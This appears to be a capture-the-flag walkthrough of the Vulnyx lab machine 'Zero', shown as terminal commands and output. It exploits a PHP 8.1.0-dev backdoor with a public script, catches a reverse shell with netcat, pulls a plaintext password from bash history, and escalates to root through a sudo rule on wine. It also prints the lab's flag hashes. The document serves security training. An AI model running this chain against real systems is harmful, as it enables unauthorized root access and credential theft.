---
date: 2024-11-16T19:45:22+08:00
title : 'Vulnyx-Zero'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80,8080 192.168.0.142 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.56 (Debian)
8080/tcp open  http    PHP cli server 5.5 or later (PHP 8.1.0-dev)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: 08:00:27:7D:73:59 (Oracle VirtualBox virtual NIC)

$ curl http://192.168.0.142/index.php
<h1>Zerodium</h1>

$ curl -I http://192.168.0.142:8080/
HTTP/1.1 200 OK
Host: 192.168.0.142:8080
Date: Sat, 16 Nov 2024 12:01:37 GMT
Connection: close
X-Powered-By: PHP/8.1.0-dev
Content-type: text/html; charset=UTF-8

$ searchsploit PHP 8.1.0-dev
PHP 8.1.0-dev - 'User-Agentt' Remote Code Execution                                         | php/webapps/49933.py

$ python 49933.py
Enter the full host url:
http://192.168.0.142:8080/

Interactive shell is opened on http://192.168.0.142:8080/
Can't acces tty; job crontol turned off.
$ id
uid=0(root) gid=0(root) groups=0(root)


$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.0.179] from (UNKNOWN) [192.168.0.142] 45366
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
root@6ad9beefaa2d:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)

root@6ad9beefaa2d:/# find / -name .docker* 2>/dev/null
/.dockerenv
root@6ad9beefaa2d:~# ls -la
total 24
drwx------ 1 root root 4096 May  5  2023 .
drwxr-xr-x 1 root root 4096 May  5  2023 ..
-rw-r--r-- 1 root root   47 May  5  2023 .bash_history
-rw-r--r-- 1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x 3 root root 4096 May  5  2023 .local
-rw-r--r-- 1 root root  148 Aug 17  2015 .profile
root@6ad9beefaa2d:~# cat .bash_history
sshpass -p 'L14mD0ck3Rp0w4' ssh liam@127.0.0.1

$ ssh liam@192.168.0.142
Linux zero 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64
Last login: Fri May  5 19:44:57 2023 from 192.168.1.10
liam@zero:~$ id
uid=1000(liam) gid=1000(liam) grupos=1000(liam)

liam@zero:~$ cat user.txt
fa2cda1dfeef0af189e4f1b6e3dd99b5

liam@zero:~$ sudo -l
Matching Defaults entries for liam on zero:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User liam may run the following commands on zero:
    (root) NOPASSWD: /usr/bin/wine

liam@zero:~$ sudo -u root /usr/bin/wine cmd
Z:\home\liam>whoami
ZERO\root

Z:\home\liam>cd Z:\root

Z:\root>dir
El volumen en la unidad Z no tiene etiqueta.
El número de serie del volumen es 0000-0000

Directory of Z:\root

16/11/2024     13:12  <DIR>         .
05/05/2023     18:29  <DIR>         ..
05/05/2023     18:43            33  root.txt
       1 file                        33 bytes
       2 directories      3,436,064,768 bytes free

Z:\root>type root.txt
e9100b368f0025971ecc987c0a3b2c8b
```
